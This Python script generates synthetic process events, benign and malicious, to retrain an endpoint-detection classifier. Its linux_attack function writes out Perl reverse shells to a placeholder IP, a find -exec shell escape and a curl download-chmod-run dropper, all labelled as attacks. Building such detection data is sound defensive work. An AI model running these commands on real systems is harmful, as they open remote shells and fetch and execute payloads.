import argparse
import json
import os
import random

import joblib

from scripts.train_models import BehavioralMLTrainer

LINUX_USERS = ["dudu", "alice", "bob", "dev"]
WINDOWS_USERS = ["john", "ava", "mike", "jane"]


def row(name, path, command_line, parent, user):
    return {
        "pid": random.randint(1000, 60000), "ppid": random.randint(500, 9000), "name": name,
        "path": path, "command_line": command_line, "parent_name": parent, "user": user,
        "is_first_seen": random.random() < 0.5, "label": 0,
    }

def hex_id(length=12):
    return "".join(random.choice("0123456789abcdef") for _ in range(length))

def linux_code_search():
    user = random.choice(LINUX_USERS)
    version = f"2.{random.randint(0, 3)}.{random.randint(1, 400)}"
    word = random.choice(["venv", "TODO", "import os", "def main", "config", "className", "class User"])
    skips = " ".join(f"--exclude-dir={d}" for d in random.sample(
        [".git", ".svn", ".hg", ".bzr", ".jj", ".sl", "node_modules"], random.randint(2, 7)
    ))
    command = random.choice([
        f"ugrep -G --ignore-files --hidden -I --encoding=UTF-8 {skips} -{random.choice('nrvil')} {word}",
        f"rg --files --hidden --glob !.git/* --sort=modified {word}",
        f"rg --hidden --max-columns 500 -n {word} /home/{user}/projects",
    ])
    return row(version, f"/home/{user}/.local/share/claude/versions/{version}", command, random.choice(["zsh", "bash", "claude"]), user)

def linux_editor_shell():
    user = random.choice(LINUX_USERS)
    shell = random.choice(["zsh", "bash"])
    app = random.choice(["/usr/share/code/code", "/usr/share/codium/codium", "/opt/cursor/cursor"])
    mark = hex_id()
    command = (f"/usr/bin/{shell} -i -l -c '{app}'  -p '\"{mark}\" + JSON.stringify(process.env) + \"{mark}\"'")
    return row(shell, f"/usr/bin/{shell}", command, os.path.basename(app), user)

def linux_tool_check():
    tool = random.choice(["curl", "wget", "python3", "node", "git", "docker", "ffmpeg", "xdg-open", "java", "nc"])
    command = random.choice([
        f"sh -c -- type {tool} > /dev/null 2>&1",
        f"sh -c command -v {tool}",
        f"sh -c command -v {tool} >/dev/null 2>&1",
        f"/bin/sh -c which {tool} 2>/dev/null",
    ])
    return row("dash", "/usr/bin/dash", command, random.choice(["speech-dispatch", "node", "code", "make", "python3"]), random.choice(LINUX_USERS))



def windows_build_tool():
    home = f"C:\\Users\\{random.choice(WINDOWS_USERS)}"
    base = home + "\\AppData\\Local\\Arduino15\\packages"
    build = f"{home}\\AppData\\Local\\Temp\\arduino\\sketches\\{hex_id(32).upper()}"
    sketch = random.choice(["Blink", "Servo_Test", "weather", "C_Test-Project", "lcd"])
    avr = f"{base}\\arduino\\tools\\avr-gcc\\7.3.0-atmel3.6.1-arduino7"
    name, path, arguments, parent = random.choice([
        ("ctags.exe", f"{base}\\builtin\\tools\\ctags\\5.8-arduino{random.randint(9, 13)}\\ctags.exe",
         f"-u --language-force=c++ -f - --c++-kinds=svpf --fields=KSTtzns --line-directives "
         f"{build}\\preproc\\ctags_target_for_gcc_minus_e.cpp", "arduino-cli.exe"),
        ("avr-g++.exe", f"{avr}\\bin\\avr-g++.exe",
         f"-c -g -Os -w -std=gnu++11 -fpermissive -fno-exceptions -mmcu=atmega328p -DF_CPU=16000000L "
         f"{build}\\sketch\\{sketch}.ino.cpp -o {build}\\sketch\\{sketch}.ino.cpp.o", "arduino-cli.exe"),
        ("cc1plus.exe", f"{avr}\\libexec\\gcc\\avr\\7.3.0\\cc1plus.exe",
         f"-quiet -mmcu=atmega328p {build}\\sketch\\{sketch}.ino.cpp -quiet -dumpbase {sketch}.ino.cpp -Os", "avr-g++.exe"),
        ("avr-size.exe", f"{avr}\\bin\\avr-size.exe", f"-A {build}\\{sketch}.ino.elf", "arduino-cli.exe"),
        ("clangd.exe", f"{base}\\builtin\\tools\\clangd\\14.0.0\\clangd.exe", f"-log=error --background-index --compile-commands-dir={build}", "arduino-language-server.exe"),
    ])
    return row(name, path, f"{path} {arguments}", parent, f"DESKTOP\\{os.path.basename(home)}")

def linux_attack():
    """Attack shapes the old training data had too few of."""
    ip, port = f"10.0.{random.randint(0, 9)}.{random.randint(2, 250)}", random.choice([443, 1337, 4444, 8443, 9001])
    folder = random.choice(["/tmp", "/var/tmp", "/dev/shm", "/run/user/1000"])
    dropped = random.choice(["update", "sshd", "cron", "systemd-helper", "x", "agent", "miner", "kthreadd",
                             "dbus-daemon", "libcache", hex_id(6), hex_id(10)])
    quote = random.choice(["'", '"'])
    name, path, command = random.choice([
        (dropped, f"{folder}/{dropped}", random.choice([f"{folder}/{dropped}", f"./{dropped}", f"{folder}/{dropped} -d"])),
        ("perl", "/usr/bin/perl",
         f"perl -e use Socket;$i={quote}{ip}{quote};$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname({quote}tcp{quote}));"
         f"if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,{quote}>&S{quote});exec({quote}/bin/sh -i{quote});}};"),
        ("perl", "/usr/bin/perl",
         f"perl -e use Socket;$a={quote}{ip}{quote};$b={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname({quote}tcp{quote}));"
         f"connect(S,sockaddr_in($b,inet_aton($a)));exec({quote}/bin/{random.choice(['sh', 'bash'])} -i{quote});"),
        ("perl", "/usr/bin/perl", f"perl -e use Socket;exec({quote}/bin/{random.choice(['sh', 'bash'])} -i{quote});"),
        ("perl", "/usr/bin/perl", f"perl -MIO -e $c=new IO::Socket::INET(PeerAddr,{quote}{ip}:{port}{quote});exec({quote}/bin/sh -i{quote});"),
        ("find", "/usr/bin/find", f"find {random.choice(['.', '/', '/home', '/etc/passwd'])} -exec /bin/{random.choice(['sh', 'bash'])} "
                                  f"{random.choice(['', '-p', '-i'])} ; -quit"),
        ("dash", "/usr/bin/dash", f"sh -c curl -s http://{ip}:{port}/{hex_id(5)} -o {folder}/{dropped} && chmod 755 {folder}/{dropped} && {folder}/{dropped}"),
    ])
    event = row(name, path, command, random.choice(["bash", "sh", "dash", "zsh", "python3"]),
                random.choice(LINUX_USERS + ["root", "www-data"]))
    event["label"] = 1
    return event

GENERATORS = {
    "linux": [linux_code_search, linux_editor_shell, linux_tool_check, linux_attack],
    "windows": [windows_build_tool],
}

def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--os", choices=["linux", "windows"], required=True)
    parser.add_argument("--per-type", type=int, default=0, help="Rows per generator (default: 150 Linux, 60 Windows)")
    args = parser.parse_args()
    random.seed(42)

    with open(f"data/training/EDR/prepared/process_events_{args.os}.json", encoding="utf-8") as f:
        events = json.load(f)
    if args.os == "linux":
        for event in events:
            if event["label"] == 1:
                event["is_first_seen"] = random.random() < 0.5

    per_type = args.per_type or {"linux": 150, "windows": 60}[args.os]
    extra = [generator() for generator in GENERATORS[args.os] for _ in range(per_type)]
    print(f"{len(events)} existing rows + {len(extra)} new rows")

    trainer = BehavioralMLTrainer()
    trainer.train_process_model(events + extra)

    out = f"data/models/EDR/candidate/{args.os}"
    os.makedirs(out, exist_ok=True)
    joblib.dump(trainer.process_model, f"{out}/process_model.pkl")
    joblib.dump(trainer.process_scaler, f"{out}/process_scaler.pkl")
    print(f"Saved to {out}. The live model is unchanged.")


if __name__ == "__main__":
    main()
                